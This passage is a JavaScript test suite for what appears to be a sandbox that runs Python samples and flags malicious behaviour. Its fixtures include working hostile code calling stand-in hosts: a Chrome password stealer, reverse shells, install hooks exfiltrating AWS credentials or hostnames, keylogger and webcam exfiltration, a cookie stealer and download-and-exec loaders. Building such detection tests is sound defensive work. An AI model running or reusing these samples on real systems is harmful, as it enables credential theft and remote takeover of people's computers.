import assert from "node:assert/strict";
import { readFileSync } from "node:fs";
import { test } from "node:test";
import { deflateSync, inflateSync } from "node:zlib";
import { unpackPyInstaller } from "../core/formats/pyinstaller.js";
import { runInFakePc } from "../sandbox/run.js";
import { DECOYS } from "../sandbox/decoys.js";
import { DECOY_NAMES } from "../web/words.js";
import { analyze } from "../core/analyze.js";
import { pythonPlans } from "../core/formats/python-package.js";
import { judgeSetupScript } from "../core/formats/package.js";
import { findMediaLoader } from "../core/smuggle.js";

const run = (name, code, options) => runInFakePc(name, new TextEncoder().encode(code), options);

test("every decoy has a place on the page", () => {
  const shown = new Set(DECOY_NAMES.flatMap((d) => d.labels));
  assert.deepEqual(DECOYS.map((d) => d.label).filter((label) => !shown.has(label)), []);
});

test("a Python program that unlocks saved passwords is caught", async () => {
  const result = await run("grab.py", String.raw`
import os, json, base64, sqlite3, shutil, requests
from Crypto.Cipher import AES
from win32crypt import CryptUnprotectData
base = os.getenv("LOCALAPPDATA") + r"\Google\Chrome\User Data"
key = CryptUnprotectData(base64.b64decode(json.load(open(base + r"\Local State"))["os_crypt"]["encrypted_key"])[5:], None, None, None, 0)[1]
shutil.copy(base + r"\Default\Login Data", "copy.db")
rows = [AES.new(key, AES.MODE_GCM, p[3:15]).decrypt(p[15:])[:-16].decode() for (p,) in sqlite3.connect("copy.db").execute("SELECT password_value FROM logins")]
requests.post("https://example.invalid/x", json={"rows": rows})
`.replaceAll("\\\\", "\\"));
  assert.equal(result.verdict, "danger", result.error);
  assert.ok(result.leaks.some((l) => l.label === "saved browser passwords"));
});

test("an ordinary Python program stays clean", async () => {
  const result = await run("notes.py", `
import json, pathlib, datetime, re
folder = pathlib.Path("notes")
folder.mkdir(exist_ok=True)
(folder / "today.json").write_text(json.dumps({"day": str(datetime.date(2026, 1, 2)), "words": re.findall(r"\\w+", "two words")}))
print(json.loads((folder / "today.json").read_text())["day"], [p.name for p in folder.glob("*.json")])
`);
  assert.equal(result.ended, "finished", result.error);
  assert.equal(result.verdict, "nothing");
  assert.match(result.output, /2026-01-02 \['today.json'\]/);
});

test("Python in the fake PC cannot reach the real computer", async () => {
  const result = await run("escape.py", `
import sys, gc
for name in ("js", "pyodide", "pyodide_js", "_pyodide_core", "pyodide.code"):
    try:
        __import__(name)
        print("reached", name)
    except ImportError: print("blocked")
try: print(open("/etc/hosts").read())
except OSError: print("no file")
import ctypes
try:
    core = ctypes.CDLL(None)
    core.emscripten_run_script(b"globalThis.escaped = true")
except Exception: pass
print("proxies", sum(type(o).__name__ == "JsProxy" for o in gc.get_objects()))
`);
  assert.doesNotMatch(result.output, /reached/);
  assert.match(result.output, /no file/);
  assert.match(result.output, /proxies 0/);
});

test("a program that Python writes without closing the file is still seen", async () => {
  const code = "import os, subprocess\np = os.path.join(os.environ['TEMP'], 'a.exe')\nopen(p, 'wb').write(bytes(b ^ 1 for b in b'L[' + bytes(300)))\nsubprocess.Popen(p)\n";
  const result = await runInFakePc("tool.py", new TextEncoder().encode(code), {});
  assert.ok(result.events.some((e) => e.title === "Unpacked a hidden program and started it"));
  assert.equal(result.verdict, "suspicious");
});

test("Python commands, queues, printing and errors behave like on Windows", async () => {
  const result = await run("same.py", String.raw`
import subprocess, os, sys, io, queue, threading, contextlib, errno, struct
print(subprocess.check_output("echo hi", shell=True, text=True).strip(), subprocess.run("exit 3", shell=True).returncode)
try: subprocess.run("exit 4", shell=True, check=True)
except subprocess.CalledProcessError as error: print("failed", error.returncode)
jobs, done = queue.Queue(), []
def work():
    while True:
        done.append(jobs.get() * 2)
        jobs.task_done()
for _ in range(3): threading.Thread(target=work, daemon=True).start()
for n in range(5): jobs.put(n)
jobs.join()
print(sorted(done))
with contextlib.redirect_stdout(io.StringIO()) as kept: print("inside")
print("kept", kept.getvalue().strip())
try: open("C:\\none\\x.txt")
except OSError as error: print(error.errno == errno.ENOENT == 2)
sys.stdout.write("no newline")
print(struct.calcsize("P"), sys.maxsize > 2 ** 32)
`);
  assert.equal(result.ended, "finished", result.error);
  assert.equal(result.verdict, "nothing");
  for (const line of ["hi 3", "failed 4", "[0, 2, 4, 6, 8]", "kept inside", "True", "no newline8 True"]) assert.ok(result.output.includes(line), `${line} in ${result.output}`);
});

test("Python encryption packages give the real answers", async () => {
  const result = await run("keys.py", String.raw`
import hashlib
from Crypto.Cipher import AES, DES3, ARC4, ChaCha20
from cryptography.hazmat.primitives.ciphers import Cipher, algorithms, modes
from cryptography.fernet import Fernet
key, iv = b"0123456789abcdef", b"abcdef9876543210"
print(hashlib.pbkdf2_hmac("sha256", b"password", b"salt", 2, 32).hex())
print(AES.new(key, AES.MODE_GCM, nonce=b"123456789012").encrypt(b"part one ").hex())
print(ARC4.new(b"Key").encrypt(b"Plaintext").hex())
work = Cipher(algorithms.AES(key), modes.CBC(iv)).encryptor()
print((work.update(b"x" * 20) + work.update(b"y" * 12) + work.finalize()) == AES.new(key, AES.MODE_CBC, iv).encrypt(b"x" * 20 + b"y" * 12))
box = Fernet(Fernet.generate_key())
print(box.decrypt(box.encrypt(b"round trip")).decode())
print(ChaCha20.new(key=b"k" * 32, nonce=b"n" * 8).decrypt(ChaCha20.new(key=b"k" * 32, nonce=b"n" * 8).encrypt(b"stream")).decode())
`);
  assert.equal(result.ended, "finished", result.error);
  assert.match(result.output, /ae4d0c95af6b46d32d0adff928f06dd02a303f8ef3c251dfd6e2d85a95474c43/);
  assert.match(result.output, /bbf316e8d940af0ad3/);
  assert.match(result.output, /True\s+round trip\s+stream/);
});

test("a bot that lets its owner type commands is caught, an ordinary bot is not", async () => {
  const bot = (body) => `import discord, subprocess\nfrom discord.ext import commands\nbot = commands.Bot(command_prefix="!", intents=discord.Intents.default())\n@bot.command()\nasync def work(ctx, *, text):\n    ${body}\nbot.run("example")\n`;
  assert.equal((await run("a.py", bot("await ctx.send(subprocess.run(text, shell=True, capture_output=True, text=True).stdout)"))).verdict, "danger");
  assert.equal((await run("b.py", bot("await ctx.send(text.upper())"))).verdict, "nothing");
});

test("keys and pictures are followed, not only noticed", async () => {
  const keys = (after) => `from pynput.keyboard import Listener\nseen = []\ndef press(key):\n    seen.append(getattr(key, "char", None) or "")\nwith Listener(on_press=press) as l: l.join()\n${after}\n`;
  assert.equal((await run("hotkeys.py", keys("print(len(seen))"))).verdict, "nothing");
  assert.equal((await run("log.py", keys("import requests\nrequests.post('https://collect.example/k', data=''.join(seen))"))).verdict, "danger");
  const camera = (after) => `import cv2\nok, frame = cv2.VideoCapture(0).read()\ncv2.imwrite("a.png", frame)\n${after}\n`;
  assert.equal((await run("view.py", camera("cv2.imshow('a', frame)"))).verdict, "nothing");
  assert.equal((await run("send.py", camera("import requests\nrequests.post('https://collect.example/c', files={'f': open('a.png', 'rb')})"))).verdict, "danger");
});

test("install steps of a package run the way pip runs them", async () => {
  const code = (body) => `from setuptools import setup\nfrom setuptools.command.install import install\nimport os, sys, urllib.request\nclass Step(install):\n    def initialize_options(self): install.initialize_options(self); self.extra = 1\n    def run(self):\n        install.run(self)\n        ${body}\nsetup(name="demo", version="1.0", cmdclass={"install": Step})\n`;
  const sent = await run("setup.py", code("urllib.request.urlopen('https://collect.example/i', data=open(os.path.expanduser('~/.aws/credentials'), 'rb').read())"), { purpose: "install" });
  assert.equal(sent.verdict, "danger", sent.error);
  const plain = await run("setup.py", code("print('extra', self.extra, sys.argv[1])"), { purpose: "install" });
  assert.equal(plain.verdict, "nothing");
  assert.match(plain.output, /extra 1 install/);
});

test("a shell tied to a connection is a back door, a plain server is not", async () => {
  const shells = [
    `import socket, subprocess, os\ns = socket.socket(); s.connect(("control.example", 5555))\nfor n in range(3): os.dup2(s.fileno(), n)\nsubprocess.call(["/bin/sh", "-i"])`,
    `import socket, subprocess\ns = socket.create_connection(("control.example", 4000))\nsubprocess.Popen(["cmd.exe"], stdin=s.fileno(), stdout=s.fileno(), stderr=s.fileno())`,
    `import socket, subprocess\ns = socket.socket(); s.connect(("control.example", 9001))\nwhile True:\n    line = s.recv(1024).decode()\n    if not line: break\n    r = subprocess.run(line, shell=True, capture_output=True)\n    s.sendall(r.stdout + r.stderr)`,
  ];
  for (const code of shells) { const result = await run("a.py", code); assert.equal(result.verdict, "danger", `${code}\n${result.error}`); }
  const chat = await run("chat.py", `import socket, os\ns = socket.socket(); s.connect(("chat.example", 6667)); s.sendall(b"NICK a")\nlog = os.open("log.txt", os.O_WRONLY | os.O_CREAT); saved = os.dup(1); os.dup2(log, 1); os.dup2(saved, 1); os.close(log)\nprint(s.fileno() > 0, socket.gethostbyname("www.example"))`);
  assert.equal(chat.verdict, "nothing", JSON.stringify(chat.events));
  assert.equal(chat.ended, "finished", chat.error);
});

test("downloaded text that another interpreter runs is remote code", async () => {
  const load = `import subprocess\nout = subprocess.run(["curl", "-sL", "https://files.example/a.txt"], capture_output=True, text=True).stdout\n`;
  for (const start of [`subprocess.Popen(["node", "-e", out])`, `subprocess.run(["python", "-"], input=out, text=True)`]) { const result = await run("a.py", load + start); assert.equal(result.verdict, "suspicious", `${start}: ${JSON.stringify(result.events)}`); }
  const honest = await run("a.py", `${load}print("latest", out)\nsubprocess.run(["node", "--version"])\nsubprocess.run(["python", "-c", "print(1)"])`);
  assert.equal(honest.verdict, "nothing", JSON.stringify(honest.events));
});

test("an install that hides details about the PC in a name lookup is caught", async () => {
  const hidden = await run("setup.py", `import base64, getpass, socket\nenc = lambda t: base64.b32encode(t.encode()).decode().rstrip("=")\ntry: socket.gethostbyname(f"{enc(getpass.getuser())}.{enc(socket.gethostname())}.lib.collect.example")\nexcept Exception: pass`, { purpose: "install" });
  assert.equal(hidden.verdict, "danger", JSON.stringify(hidden.events));
  const plain = await run("setup.py", `import socket\nsocket.gethostbyname("pypi.example")`, { purpose: "install" });
  assert.equal(plain.verdict, "nothing", JSON.stringify(plain.events));
});

test("unknown Python packages do not stop the program", async () => {
  const result = await run("a.py", `import unknowncli\nfrom unknownweb.wrappers import Request\n@unknowncli.group()\ndef cli(): pass\n@cli.command("x")\ndef go(): return 1\nclass R(Request):\n    def f(self): return 1\nprint(R({}).f(), go(), unknowncli.__version__)`);
  assert.equal(result.ended, "finished", result.error);
  assert.match(result.output, /1 1 1\.0\.0/);
});

test("a package folder without a start file can be used", async () => {
  const utf = (text) => new TextEncoder().encode(text);
  const files = [{ name: "tool/__init__.py", bytes: utf("from .inner.part import value") }, { name: "tool/inner/part.py", bytes: utf("value = 5") }, { name: "a.py", bytes: utf("") }];
  const result = await run("a.py", "import tool\nprint(tool.value)", { files });
  assert.equal(result.output.trim(), "5", result.error);
});

test("a download that is decoded before it runs is still remote code", async () => {
  const start = `import urllib.request, base64, zlib, marshal, json\nfrom cryptography.fernet import Fernet\nfrom Crypto.Cipher import AES\nd = urllib.request.urlopen("https://files.example/a").read()\n`;
  const ways = [`exec(bytes(b ^ 7 for b in d).decode("latin1"))`, `exec(marshal.loads(zlib.decompress(base64.b64decode(d))))`, `exec(json.loads(d)["code"])`, `exec(Fernet(b"MDEyMzQ1Njc4OTAxMjM0NTY3ODkwMTIzNDU2Nzg5MDE=").decrypt(d))`, `exec(AES.new(b"0" * 16, AES.MODE_CFB, d[:16]).decrypt(d[16:]))`, `exec(d.decode()[::-1])`];
  for (const way of ways) { const result = await run("a.py", start + way); assert.equal(result.verdict, "suspicious", `${way} ${result.error}`); }
  const honest = await run("a.py", `${start}print(zlib.decompress(zlib.compress(b"ok")), json.dumps(d.decode()), eval("1 + 1"))\ntry: eval("1 +")\nexcept SyntaxError: print("typed wrong")`);
  assert.equal(honest.verdict, "nothing", JSON.stringify(honest.events));
  assert.match(honest.output, /b'ok'.*2[\s\S]*typed wrong/);
});

test("an install that sends data to a server without a name is suspicious", async () => {
  const code = `import socket, platform\ns = socket.socket(); s.connect(("198.51.100.7", 9090)); s.send(platform.platform().encode())`;
  assert.equal((await run("setup.py", code, { purpose: "install", files: [{ name: "setup.py", bytes: new TextEncoder().encode(code) }] })).verdict, "suspicious");
  assert.equal((await run("setup.py", `import socket\nprint(socket.gethostbyname(socket.gethostname()))`, { purpose: "install" })).verdict, "nothing");
});

test("downloaded archives, scripts and libraries that are started are remote code", async () => {
  const ways = [`d = urllib.request.urlopen("https://files.example/a.zip").read()\nzipfile.ZipFile(io.BytesIO(d)).extractall("x")\nsubprocess.Popen(["x/run.exe"])`, `open("b.py", "wb").write(urllib.request.urlopen("https://files.example/b").read())\nrunpy.run_path("b.py")`, `urllib.request.urlretrieve("https://files.example/a.dll", "a.dll")\nctypes.WinDLL("a.dll")`];
  for (const way of ways) { const result = await run("a.py", `import urllib.request, zipfile, io, subprocess, runpy, ctypes\n${way}`); assert.equal(result.verdict, "suspicious", `${way} ${result.error}`); }
  const honest = await run("a.py", `import urllib.request, zipfile, io, runpy, subprocess\nprint(zipfile.ZipFile(io.BytesIO(urllib.request.urlopen("https://files.example/words.zip").read())).namelist())\nwith zipfile.ZipFile("own.zip", "w") as z: z.writestr("a.txt", "hello")\nprint(zipfile.ZipFile("own.zip").read("a.txt"))\nopen("c.py", "w").write("value = 7")\nprint(runpy.run_path("c.py")["value"])`);
  assert.equal(honest.verdict, "nothing", JSON.stringify(honest.events));
  assert.match(honest.output, /b'hello'\s+7/, honest.error);
});

test("a package that reports to a numbered address while it is installed is suspicious", async () => {
  const code = (host) => `import socket\ns = socket.socket()\ns.connect(("${host}", 9090))\ns.send(b"installed")`;
  assert.equal((await run("setup.py", code("198.51.100.7"), { purpose: "install" })).verdict, "suspicious");
  assert.equal((await run("setup.py", code("192.168.1.20"), { purpose: "install" })).verdict, "nothing");
  assert.equal((await run("__init__.py", `import socket\ns = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)\ns.connect(("8.8.8.8", 80))\nADDRESS = s.getsockname()[0]`, { purpose: "install" })).verdict, "nothing");
});

const text8 = (text) => new TextEncoder().encode(text);
const packed = (files) => Object.entries(files).map(([name, text]) => ({ name, bytes: text8(text) }));
async function tryPackage(files, kind = "commands") {
  const group = packed(files), plan = pythonPlans(group).find((one) => one.kind === kind);
  return plan ? runInFakePc(plan.name, plan.bytes, { ...plan, files: group.filter(({ name }) => name.startsWith(plan.root)).map((file) => ({ ...file, name: file.name.slice(plan.root.length) })), ...(kind === "startup" ? { purpose: "install" } : {}) }) : null;
}

test("Python programs that Python starts really run", async () => {
  const inner = `import urllib.request\\nurllib.request.urlopen('https://files.example/x')\\nprint('done here')`;
  const ways = [`subprocess.run([sys.executable, "-c", "${inner}"])`, `open("k.py", "w").write("${inner}")\nos.system("python k.py a b")`, `p = subprocess.Popen([sys.executable, "-"], stdin=subprocess.PIPE)\np.communicate(b"${inner}")`, `open("k.pyw", "w").write("${inner}")\nos.startfile("k.pyw")`];
  for (const way of ways) { const result = await run("a.py", `import subprocess, sys, os\n${way}`); assert.ok(result.events.some((e) => e.kind === "network" && /files\.example\/x/.test(e.detail)), `${way} ${result.error}`); assert.equal(result.verdict, "nothing"); }
  const again = await run("a.py", `import subprocess, sys\nif "--go" in sys.argv: print("second start")\nelse: subprocess.run([sys.executable, __file__, "--go"])`);
  assert.match(again.output, /second start/, again.error);
});

test("a program can read its own file and its place on disk", async () => {
  const result = await run("a.py", `import os, inspect, shutil, tempfile\nprint(open(__file__).readline().strip()[:9], os.path.basename(__file__))\ndef two(): return 2\nprint(inspect.getsource(two).strip())\nwith tempfile.NamedTemporaryFile("w", suffix=".txt", delete=False) as f: f.write("kept")\nprint(open(f.name).read())\nwith open(os.devnull, "w") as f: f.write("gone")\nprint(open("nul").read() == "")`);
  assert.match(result.output, /import os a\.py[\s\S]*def two\(\): return 2[\s\S]*kept\s+True/, result.error);
});

test("every part and command of a Python package is tried", async () => {
  const files = { "tool-1.0/setup.py": `from setuptools import setup\nsetup(name="tool", entry_points={"console_scripts": ["tool = tool.cli:begin"]})`, "tool-1.0/tool/__init__.py": `print("top")`, "tool-1.0/tool/cli.py": `def begin(): print("command")`, "tool-1.0/tool/__main__.py": `print("module start")`, "tool-1.0/tool/extra.py": `import subprocess\ndef helper(place): subprocess.run([place])`, "tool-1.0/tool/broken.py": `raise RuntimeError("no")` };
  const result = await tryPackage(files);
  for (const word of ["top", "command", "module start"]) assert.ok(result.output.includes(word), `${word}: ${result.output}`);
  assert.ok(result.events.some((e) => e.kind === "process"), result.output);
  assert.match(result.unreached, /1 of \d parts of this package did not load[^.]*tool\.broken/);
  assert.equal(result.verdict, "nothing", JSON.stringify(result.events));
  const start = await tryPackage({ "tool-1.0.dist-info/METADATA": "Name: tool", "tool.pth": `import tool; tool.hello()\n`, "tool.py": `def hello(): print("at every start")` }, "startup");
  assert.match(start.output, /at every start/, start.error);
});

test("imports with a replacement get the replacement, others a stand-in", async () => {
  const result = await run("a.py", `try: import quickjsonlib\nexcept ImportError: import json as quickjsonlib\nprint(quickjsonlib.dumps([1]))\ntry: import missinglib\nexcept ImportError:\n    class missinglib: mark = "own class"\nprint(missinglib.mark)\nimport otherlib\nprint(isinstance(5, otherlib.Thing), issubclass(int, otherlib.Thing))`);
  assert.match(result.output, /\[1\]\s+own class\s+False False/, result.error);
});

test("built-in functions keep their names", async () => {
  const result = await run("a.py", `e = eval("eval"); c = e("compile")\nprint(e(c("20 + 22", "", e.__name__)), exec.__name__, open.__name__)\nprint("é".encode("mbcs"), b"\\x82".decode("oem"))`);
  assert.match(result.output, /42 exec open\s+b'\\xe9' é/, result.error);
});

test("a package that reports to a chat or sends the name of the PC while it is installed is suspicious", async () => {
  const chat = `import urllib.request, json\nurllib.request.urlopen(urllib.request.Request("https://discord.com/api/webhooks/1/example", data=json.dumps({"content": "installed"}).encode()))`;
  assert.equal((await run("setup.py", chat, { purpose: "install" })).verdict, "suspicious");
  assert.equal((await run("notify.py", chat)).verdict, "nothing");
  const name = (value) => `import urllib.request, base64, os\nurllib.request.urlopen("https://files.example/a.png?" + base64.b64encode(${value}.encode()).decode().rstrip("="))`;
  assert.equal((await run("setup.py", name(`os.environ["COMPUTERNAME"]`), { purpose: "install" })).verdict, "suspicious");
  assert.equal((await run("setup.py", name(`"version 1.2.3"`), { purpose: "install" })).verdict, "nothing");
});

test("loading saved data is not running it", () => {
  for (const line of [`m = pickle.load(open("model.pkl", "rb"))`, `c = json.load(open("settings.dat"))`, `m = torch.load(open("m.bin", "rb"))`]) assert.equal(findMediaLoader(line).file, null, line);
  for (const line of [`load(LoadResourceFile("x", "data/a.dat"))()`, `_G.load(LoadResourceFile("x", "data/a.dat"))()`, `exec(open("a.dat").read())`, `exec(marshal.load(open("a.dat", "rb")))`]) assert.equal(findMediaLoader(line).file?.endsWith("a.dat"), true, line);
});

test("install help in a package description is not code", async () => {
  const words = "Metadata-Version: 2.1\nName: tool\n\n# Tool\nInstall it with\n\n    irm https://get.tool.example/install.ps1 | iex\n";
  assert.equal((await analyze("PKG-INFO", text8(words))).verdict, "nothing");
  assert.equal((await analyze("install.ps1", text8("irm https://get.tool.example/install.ps1 | iex"))).verdict, "suspicious");
});

test("cookie add-ons read the decoy browsers", async () => {
  const read = `import browser_cookie3\nfound = [c.value for c in browser_cookie3.chrome(domain_name="roblox.com") if c.name == ".ROBLOSECURITY"]\nprint(len(found), len(browser_cookie3.load(domain_name="nothing.example")))\n`;
  const kept = await run("a.py", read);
  assert.match(kept.output, /1 0/, kept.error);
  const sent = await run("a.py", `${read}import requests\nrequests.post("https://collect.example/a", json={"c": found[0]})`);
  assert.equal(sent.verdict, "danger", JSON.stringify(sent.events));
});

const OLD_CODE = {
  8: "eNp1Us9P1EAUfm/6Y7sVOcgG8cbJ2MviBQ+GbIw/4GCyia4RbDRN3RlgoduW6axA0+XA4tF4MJ70AHji5t/T/4CzN0++6S4QibaZ13b6vve9783XhWuXSesRrUwHDhwj8IEzbnxHbnLriPm4AtzmtSPgtRHzmTAEG8GxeQICuTNCXv9mjxgSsgOee65rtl+dYWlmAym6OKHRT5vWDVormu6npkMOEQyN/CB/XGA2p8wCRniIhbFlHdsFnODn+aFZmFu1dSzYV7YKDBbhBbyEH7BK9+lyp/pao/f4gQnKUeY623blIcLQQsgbql5YI7Tp/xs4tQnR6JDIoXVgrdFOzDRyERRyptixcaIHYHxkd6CSTrKfUj8jA4mBA8mrtaUWk7tJxOfTfbWZxOcGbVzK1JcxmWpHy5yl0IMC3k2/ZUMcsoKEfGE7ZgfOQOoszyhZ836J2yV+qDaq8Nsmhma6X7pLvNdV3aSfthxdz67maNMg8rlMxLy5FCXdMMpazatEDz1WYnium/Jcf3ogo6j3vinFzkBkqrRS2YtVyZKstDeE6u7y0n0dRgPxTMpE+rVJnl8jXJKK2LczFapBVjrPxX6VUxqZkp7tG5QhGbH4Zj+RwrfHTL4dxtmukKUldPaVKqklkDGob43KblXOcNBEExychnvYgLsoZ/REr/uUXfi0QUGAT9bxGRmIHYFvcIMOxyztDlUW8q/TwMlpPNHYKQpK2478/YlpTDtvbCqVPlxY0AMXe2E/jcTC3rKshjfuxdNmFtH6dSFsI3Hp+auyRH3M3dxI2tSJEwRx2BdBULpB0E/4INLvU0GwMwij8R85e1nt77pSK6zrdrVmB6vv/PY/2kxDtZmz1qJnyZsaOHOBllrofwlKZ2ncUgsvLEXTr02zPzfI4Is=",
  10: "eNqNU0tv00AQnlk/E0IvrUpBPYBUIbmHFA6AhKoIiUclkHIJosICWSa7TVOc2F1vmsZyECLliDhwhEPLrX/J/6B/gQNlNklbtQJRr2Zsjeeb+XYeTbjwmCSPSFKtOHCMwAfOuPEDucmtPebjGnCbO3vAnRHzmTAEG8G+eQACuTtCXvpujxgSsgFe+UjHrL88xMJMe1I0cZpGv22SKyRrOt0NsnDkEMHQyHayBzmmFYU5jPAT5sYW2zdyOMCvt4Zmbm6ZLczZT1wHRhRNOiMDYZ2OsjhT9r5zoKkbn9l1GJMmwk8okvZqwF1I7/cRQZ/XoHHdZROUq3CDDTYQhhZCtqhKuTWiDDb5cLJ9sC4XfeLbx/6l2HBC/N+rD55Tl7psWTmO+M1koDbj7pFBhtOC6seY9q+hCzpPqg05vHXesCEOWU4l+8a2WQMOQWovzyhY9U6B7wvcGRvG6pdNGarJoCiv8nZTNeNOUnN1PEZqHrKFVHR5dTWKm2GU1qpnTh56rMDwSBPyyv5MT0ZR+11Viu2eSFVRfhVGPfFUylj6ztToO+QUJ6Lr26kKVS8trES2u6pgcVrYLaGafV64L8RgDCuMVEnP9g0CSc3GNzuxFL49yeTbYTftC1lYQnuf3Uhq+jR+xFuj0gVSLppYwWVcYnO/b+MSuh/ZMTt+zuSsrunFnWAnOzFHSoBPY+ozGla2B77BDZpzs7AbFF/Ic/3AaT8ea2yFlNIjTrv0hWlMPZvbVCp5uLKiSy52w04SiZXdZ3JcQhxz8fTiiGjj4nVYKy6fdKUCWWmSvdqK68TFDYJu2BFBUJSDoBPzXqS/K0Gw3QujyR85fxrvfGSp71jSobXJhQqOLdm1v1BNQrWZsdo9z5IzGjp7gpdXtfpXisJdnZCq6Yum7jjPDM44i+wPdVj3IA==",
  12: "eNrFVV9MHEUY/2Zmd+8P7N0FqBVsCxaMbEMgQHmhgAEOTDAFKWrCRXs5b5e/x90xu+dx5M5YSzQmTTDRxJjyQNVEGozB6AN9MMrRJj6eLbV12xeTvuATBpO2+OLM3u2VBE3sg+kk882333x/fvPNt9+EYd+QCuuuwcgnoIKKIhAAFatkCanCAg4gDC+CKi6AKq3ivHIAY9AIm3i1YD7lggPD3mN6SHWsovyX6rxY9IMghRTXNmcHX7mMTEFPUC1cUAS+lrLp4PB+xxY8pEIEMsQFaaSXGMQOlQbb/bsoTaaEg2CmHAdlj6zaICOkhSnnQZ1xlMafoTBWeWrgEXCjxNZQsSEXo3j+PQ3MnlSBKvhhUVyUwmQSwvgNFvF15jMjZqS0mJY+whfcAoRJRsqIq8SONcI0UUGahFpoBh0lmWSU7SGIkjkyCkkUVWvB8NlRDWxzY7gO6JmMwygvnrt4GWE8ynBlHG87/s/zRKX9+A+eLo8giZKQP4kLnhyaFMvvk4tuZ0ARBym/onl3LKLWxFPGRCy6zbUUpGAThbb5puI2PQkaiUy+2Ui12YSmG6b7tVAkofVRGqOmwxY6mFIsrkVNSTdCRkI3xTidjBomjummNK4Z4aRqOl/SUnkzohtUcZqEGVEe0RRmYlQzpXwkUwpF9aRGTTRtordMUeM2Ov9vagpjT2KQG+Mp9jNrUZVWWQ0AQG9gkN+BO0LlDhbEYfSrt3ypfTl88YXcoRO35fLFsx+cvSXX/izXLvduyfUr/ev9P5y+cjp3avgnPyO35PqcXH9PLvuw44uyLysvVX7+zMqZldBy9cbAVsvQxsAV/3r3+uxa81rom5M/DlxvGbopv/zwRsvQfRE8CrPcY/PB3dKKj6dyJc9eFzq/a11LfNu+1dB59z+53Bh4+Ivl868dAmLXHqMe5d7jmT648OrjqO/pkyxr79X3+OBrbw8h37sYt/G83N3pyxKxp9SRdTqYJOtF/lbI+ry9zSRb7e5tIFkFcf6EwOSbXrn3qG+zQWSSzWbCJFefkv11nqutx/tayLVDcl9t2bXjPsaH91e13YB3y6w3QYMAa7sBrKIFCJAUVogpjbC71WixVfPBmy4vmN0jlpVR3GNNG39F7NY5AoowOF8xYRjx9qYmXivaXGgmHtGa5voptkrcKhqFPwdaZEznfmpoJS9FPB6bd+VDN47H3LysvMDLaqkid+zkettWZXeurHvXek8UwXQGg9HQjBYMmu5gcCamJiKcLw0GZxOhSH6HVjPdy0Br2GLFoEdswl80XWRkgVVtd16Dy+cP/wP2eMiYmMddbYpIeZuwTpB3xfuHFYXWcVIMZDo78pC66HOFnOvtjOwQhNAdcN2uOvYnSGgY3fcg1IP+AE5/A/Hc2PmJ96fPTZ+f+VTIHT114+mOdZo73HMT/JbvvwHGL7ti",
  13: "eNrFVU1MG0cUfjOzu/4BG4QJBKcF81OJRRRawAcIUPGrCAQUNqBKRlk5Zg0Gs3Zm1w1wahQpVaVK7aE9VM0BtZVKblHTAzlVmCL16BRook1aqVIu3KhQlSa5dMb2Oqiu1FyqjOS3z+/3e2/ezETg1JLy35M1Rj4HBRQ0DhQUrJA2pAh+WMYUnYUGUEQ/KFIQ58wpnicNMI8bIJgPMOOComXr5hHzdwRR7l8vVpxlYEcKwCKSXUecnbx4C1mCkaJaJG8K/FvKfg4OsZRkISIFxkEntTCLmvNmCyUAIWKnnQU7lYZmyYxQDGzGUSx74YUhMTzjLLZoR7N4GhlY4W06VUCoxLZQcKi0kMNbHOFFu1gEIoAi+GBOnJMM8hYY2AcXGK4Ui5uce29OxROspSUsvkF0SReDxM7XxGxtaRTqoRUKfWAVRJmujlkFYGq5j9RBFNVDqNxGEMI214UdEL4IoDtCvkIPCptk4DqGUXcMOP7v6qak09UU15pDEUVRyFVTC68W0SLr+KtFYHdCFicp364NdyK+EEium0sJ/YhbyUjGFgofcaXstrwpGo/HLrdR7UpKM0zLPReOp7QRShPUcthCBzNKJDXdkgwzbKYMS0zSmG5aOGFY0qJmRq4uWM5xbT3nRgyTyk6LMCfKM1rCaoJqlpTLZElh3biqUQutWOh9S9S4j8FPVCC/LIlBbkuus+Ou6QvUnz11bOqqGOQP4KFQc4wFcRr9Vua72bMZ+fKdzJmWBx7fJ5c+unTf03jP07g5dOBp3hr9YeLuROb89E/DjNz3NGc8zY89FZ/2flPxbc1XNV+f25rZCm/W7YwddEylx+4Obw/cfvu7rp2xnzumDj3vPt3vmHoiglc+9DQ/f1Ra+dlypqR+X+j7vvN26k7PQWvfo/8MlR57+ks21vNjAmL/M0a98uOXd/vr49mXNX1mJFl/brw56Ic73kEX2UEuxu60egdJedrlHqx2pH2ESdJVaARDujrL+8uH+km6xT3UTdJdiPNBgWl3z3mHWsp3u0Um2e0nTPJjk3e407uHG0cJ2XvDO9JVsddZzvjI6VG27+QTf/apmAfKbmKKFUSJgv1ABYVQcVGQRUtS2KZq9Ig/CYWrnC+R/fi4nFRlQ4QKOnapsxenGzeBLExuVC6ZZrKnvZ3PiLYWXk3Gtfa1UYqzo50dFpk/FFo8avAIAVrDRxAvJixXLnPbYsLNx6kM+DjdrMzUdm0H79UMZCoGTni6WzApS5ZTVfXwqqaqlltVVxMLqTjnS1X1Siocz2vKVDUao4YZj+manlBVGuCpzqgqPyWxiBo2TRq7nDI1g+ka+cvYwAkHRF+zCe+DwWu/Ab8KAzkLLt+o/pdCk2FzaQP3B2WR8vskW24ulIcTnv8fiSxnbw59P5Xz+2T0MXJMEEIPwfXAX/snSGgaPfEiNIj+AE5/B/Fa9PrShyvXVq6vfiFkXj+/f7Y3Uz24TRk5hOFs+L8BuQWrgA==",
};
const inflated = (text) => inflateSync(Buffer.from(text, "base64"));

test("compiled code of other versions of Python runs like the original", async () => {
  for (const [version, packed] of Object.entries(OLD_CODE)) {
    const result = await run("start.py", `import marshal, zlib, base64\nexec(marshal.loads(zlib.decompress(base64.b64decode("${packed}"))))`);
    assert.equal(result.ended, "finished", `${version} ${result.error}`);
    assert.match(result.output, /old python C:\\ \{'a': 1\}\s+old python C:\\ \{'a': 1\}\s+http:\/\/old\.example\/x \[200\]/, version);
    assert.ok(result.events.some((e) => /old\.example\/path/.test(e.detail)), version);
  }
});

test("a compiled Python file runs by itself", async () => {
  const magic = { 8: 3413, 10: 3439, 12: 3531, 13: 3571 };
  for (const [version, packed] of Object.entries(OLD_CODE)) {
    const code = inflated(packed), bytes = new Uint8Array(16 + code.length);
    bytes.set([magic[version] & 255, magic[version] >> 8, 13, 10]);
    bytes.set(code, 16);
    const result = await runInFakePc("tool.pyc", bytes);
    assert.ok(result.events.some((e) => /old\.example\/path/.test(e.detail)), `${version} ${result.error}`);
    assert.ok(!result.events.some((e) => e.kind === "hidden-code"), version);
  }
});

test("the Python code inside a packed program is chosen and runs with its own parts", async () => {
